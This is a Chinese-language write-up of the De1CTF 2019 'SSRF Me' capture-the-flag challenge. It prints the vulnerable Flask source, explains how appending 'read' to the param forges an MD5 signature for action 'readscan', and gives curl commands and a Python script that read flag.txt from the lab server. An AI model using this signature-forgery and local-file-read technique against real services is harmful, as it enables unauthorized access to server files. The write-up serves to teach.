# Writeup 4 [De1CTF 2019] SSRF Me

该 Writeup 包含源码审计、漏洞分析、攻击步骤和最终 Payload。



## 一、题目信息

- **题目名称**：[De1CTF 2019] SSRF Me
- **靶机地址**：`http://8a11100b-47fd-4ad4-9c39-d71e99068c51.node5.buuoj.cn:81/`
- **提示**：flag is in ./flag.txt
- **目标**：读取服务器上的 `flag.txt` 文件

---

## 二、源码审计

访问首页，获得 Flask 应用源码（已格式化并添加注释）：

```python
#! /usr/bin/env python
#encoding=utf-8
from flask import Flask, request
import socket
import hashlib
import urllib
import sys
import os
import json

reload(sys)
sys.setdefaultencoding('latin1')

app = Flask(__name__)
secert_key = os.urandom(16)  # 16字节随机密钥，用于签名

class Task:
    def __init__(self, action, param, sign, ip):
        self.action = action
        self.param = param
        self.sign = sign
        self.sandbox = md5(ip)  # 基于 IP 创建沙箱目录
        if not os.path.exists(self.sandbox):
            os.mkdir(self.sandbox)

    def Exec(self):
        result = {'code': 500}
        if self.checkSign():                     # 签名验证
            if "scan" in self.action:            # 扫描动作
                tmpfile = open("./%s/result.txt" % self.sandbox, 'w')
                resp = scan(self.param)          # 发起请求，取前50字符
                if resp == "Connection Timeout":
                    result['data'] = resp
                else:
                    tmpfile.write(resp)
                    tmpfile.close()
                result['code'] = 200

            if "read" in self.action:            # 读取动作
                f = open("./%s/result.txt" % self.sandbox, 'r')
                result['code'] = 200
                result['data'] = f.read()

            if result['code'] == 500:
                result['data'] = "Action Error"
        else:
            result['code'] = 500
            result['msg'] = "Sign Error"
        return result

    def checkSign(self):
        return getSign(self.action, self.param) == self.sign

@app.route("/geneSign", methods=['GET', 'POST'])
def geneSign():
    param = urllib.unquote(request.args.get("param", ""))
    action = "scan"                     # 注意：action 固定为 "scan"
    return getSign(action, param)

@app.route('/De1ta', methods=['GET', 'POST'])
def challenge():
    action = urllib.unquote(request.cookies.get("action"))
    param = urllib.unquote(request.args.get("param", ""))
    sign = urllib.unquote(request.cookies.get("sign"))
    ip = request.remote_addr
    if waf(param):
        return "No Hacker!!!!"
    task = Task(action, param, sign, ip)
    return json.dumps(task.Exec())

@app.route('/')
def index():
    return open("code.txt", "r").read()

def scan(param):
    socket.setdefaulttimeout(1)
    try:
        return urllib.urlopen(param).read()[:50]   # 只取前50字符
    except:
        return "Connection Timeout"

def getSign(action, param):
    return hashlib.md5(secert_key + param + action).hexdigest()

def md5(content):
    return hashlib.md5(content).hexdigest()

def waf(param):
    check = param.strip().lower()
    if check.startswith("gopher") or check.startswith("file"):
        return True
    return False

if __name__ == '__main__':
    app.debug = False
    app.run(host='0.0.0.0', port=80)
```

---

## 三、漏洞分析

### 3.1 核心逻辑

`/De1ta` 路由接收：

- Cookie `action`：执行的动作（必须同时包含 `"scan"` 和 `"read"` 才能先获取 flag 再读取）
- Cookie `sign`：签名，用于验证请求合法性
- GET 参数 `param`：要扫描的目标

执行流程：

1. 验证 `sign` 是否等于 `md5(secret + param + action)`
2. 如果 `"scan" in action`，执行 `scan(param)`，将结果（前50字符）写入 `./[IP的MD5]/result.txt`
3. 如果 `"read" in action`，读取 `result.txt` 内容并返回

### 3.2 签名机制

- 签名算法：`md5(secret_key + param + action)`
- `/geneSign` 路由可以生成签名，但其 `action` **固定为 `"scan"`**，只能生成 `md5(secret + param + "scan")`
- `/De1ta` 中的 `action` 由用户通过 Cookie 控制

### 3.3 关键漏洞

我们需要同时执行 `scan` 和 `read`，即 `action` 应包含这两个子串（例如 `action="readscan"`）。

此时需要的签名是：

```
md5(secret + param + "readscan")
```

但我们只能从 `/geneSign` 获取 `md5(secret + param + "scan")` 形式的签名。

**如何让两者相等？**

观察字符串拼接：

- 我们需要的：`param + "readscan"`
- 我们能生成的：`param' + "scan"`

如果令 `param' = param + "read"`，则：

```
param' + "scan" = param + "read" + "scan" = param + "readscan"
```

**完全相等！** 因此签名相同。

### 3.4 WAF 绕过

WAF 只检查 `param` 是否以 `gopher` 或 `file` 开头，`flag.txt` 不匹配，直接通过。

---

## 四、攻击步骤

### 4.1 获取签名

访问 `/geneSign`，`param` 设置为 `flag.txtread`：

```
GET /geneSign?param=flag.txtread
```

服务器计算：`md5(secret + "flag.txtread" + "scan") = md5(secret + "flag.txt" + "readscan")`

返回签名，例如 `15ff9608015cf1ee0d3388a73112bb06`

### 4.2 读取 Flag

访问 `/De1ta`，设置：

- Cookie `action=readscan`
- Cookie `sign=15ff9608015cf1ee0d3388a73112bb06`
- GET 参数 `param=flag.txt`

```
GET /De1ta?param=flag.txt
Cookie: action=readscan; sign=15ff9608015cf1ee0d3388a73112bb06
```

服务器执行：

1. 签名验证通过
2. `scan("flag.txt")` 读取文件前50字符，写入沙箱
3. `read` 读取沙箱文件内容并返回

---

## 五、最终 Payload

### 5.1 浏览器手动操作

1. 获取签名：

   ```http
   http://cd36d3f0-ca2a-47db-9057-70a71c91bfc5.node5.buuoj.cn:81/geneSign?param=flag.txtread
   ```

   记录返回的签名：

   ```
   79c90d54763cd579a3c4189b8e359317
   ```

   

2. 使用开发者工具设置 Cookie：

   ```javascript
   document.cookie = "action=readscan";
   document.cookie = "sign=79c90d54763cd579a3c4189b8e359317";
   ```

3. 访问：

   ```http
   http://cd36d3f0-ca2a-47db-9057-70a71c91bfc5.node5.buuoj.cn:81/De1ta?param=flag.txt
   ```

   页面返回：

   ```
   {"code": 200, "data": "flag{cf4a3d85-f7f4-4e58-87c3-b3d5542516e1}\n"}
   ```

   

### 5.2 curl 命令

在 Windows 10环境下：

a. 使用 `for` 循环捕获输出

在 **命令提示符** 窗口中执行：

```cmd
C:\Users\Administrator>for /f %i in ('curl -s "http://cd36d3f0-ca2a-47db-9057-70a71c91bfc5.node5.buuoj.cn:81/geneSign?param=flag.txtread"') do set SIGN=%i
```

输出：

```
C:\Users\Administrator>set SIGN=79c90d54763cd579a3c4189b8e359317

C:\Users\Administrator>
```

然后执行：

```cmd
C:\Users\Administrator>curl -b "action=readscan; sign=%SIGN%" "http://cd36d3f0-ca2a-47db-9057-70a71c91bfc5.node5.buuoj.cn:81/De1ta?param=flag.txt"
```

输出：

```
C:\Users\Administrator>curl -b "action=readscan; sign=%SIGN%" "http://cd36d3f0-ca2a-47db-9057-70a71c91bfc5.node5.buuoj.cn:81/De1ta?param=flag.txt"
{"code": 200, "data": "flag{cf4a3d85-f7f4-4e58-87c3-b3d5542516e1}\n"}
C:\Users\Administrator>
```

b. 直接嵌入签名（最简单，推荐）

1. **先手动获取签名**：
   在浏览器中访问：

   ```http
   http://cd36d3f0-ca2a-47db-9057-70a71c91bfc5.node5.buuoj.cn:81/geneSign?param=flag.txtread
   ```

   页面返回签名：

   ```
   79c90d54763cd579a3c4189b8e359317
   ```

2. **用这个签名执行 curl**：

   在 **命令提示符** 窗口中执行：

   ```cmd
   C:\Users\Administrator>curl -b "action=readscan; sign=79c90d54763cd579a3c4189b8e359317" "http://cd36d3f0-ca2a-47db-9057-70a71c91bfc5.node5.buuoj.cn:81/De1ta?param=flag.txt"
   ```

   页面返回：

   ```cmd
   C:\Users\Administrator>curl -b "action=readscan; sign=79c90d54763cd579a3c4189b8e359317" "http://cd36d3f0-ca2a-47db-9057-70a71c91bfc5.node5.buuoj.cn:81/De1ta?param=flag.txt"
   {"code": 200, "data": "flag{cf4a3d85-f7f4-4e58-87c3-b3d5542516e1}\n"}
   C:\Users\Administrator>
   ```

### 5.3 Python 脚本

```python
import requests

target = "http://cd36d3f0-ca2a-47db-9057-70a71c91bfc5.node5.buuoj.cn:81"

# 1. 获取签名
sign = requests.get(f"{target}/geneSign", params={"param": "flag.txtread"}).text.strip()
print(f"[+] Sign: {sign}")

# 2. 读取 flag
cookies = {"action": "readscan", "sign": sign}
params = {"param": "flag.txt"}
resp = requests.get(f"{target}/De1ta", cookies=cookies, params=params)

print(f"[+] Response: {resp.text}")

# 3. 解析 flag
import json
try:
    data = resp.json()
    if data.get("code") == 200:
        print(f"\n🎉 Flag: {data['data']}")
    else:
        print(f"[-] Error: {data}")
except:
    print(f"[-] Raw response: {resp.text}")
```

---

运行结果：

```python
[+] Sign: 79c90d54763cd579a3c4189b8e359317
[+] Response: {"code": 200, "data": "flag{cf4a3d85-f7f4-4e58-87c3-b3d5542516e1}\n"}

🎉 Flag: flag{cf4a3d85-f7f4-4e58-87c3-b3d5542516e1}


进程已结束，退出代码为 0
```

---

## 六、漏洞原理总结

|   组件   | 作用                  | 可控性                  |
| :------: | --------------------- | ----------------------- |
| `param`  | 扫描目标/文件路径     | 完全可控                |
| `action` | 执行动作（scan/read） | 完全可控（Cookie）      |
|  `sign`  | 请求签名              | 需通过 `/geneSign` 获取 |

**核心漏洞**：`/geneSign` 的 `action` 固定为 `"scan"`，但通过巧妙构造 `param`（在原 `param` 后追加 `"read"`），使得生成的签名与 `action="readscan"` 时的签名完全一致，从而绕过签名验证。

**本题其实不是 SSRF 漏洞**，而是**签名逻辑设计缺陷**。题目名 "SSRF Me" 具有误导性，实际考察的是对字符串拼接和签名机制的理解。

---

Writeup 完成于 2026-04-29

✌✌✌

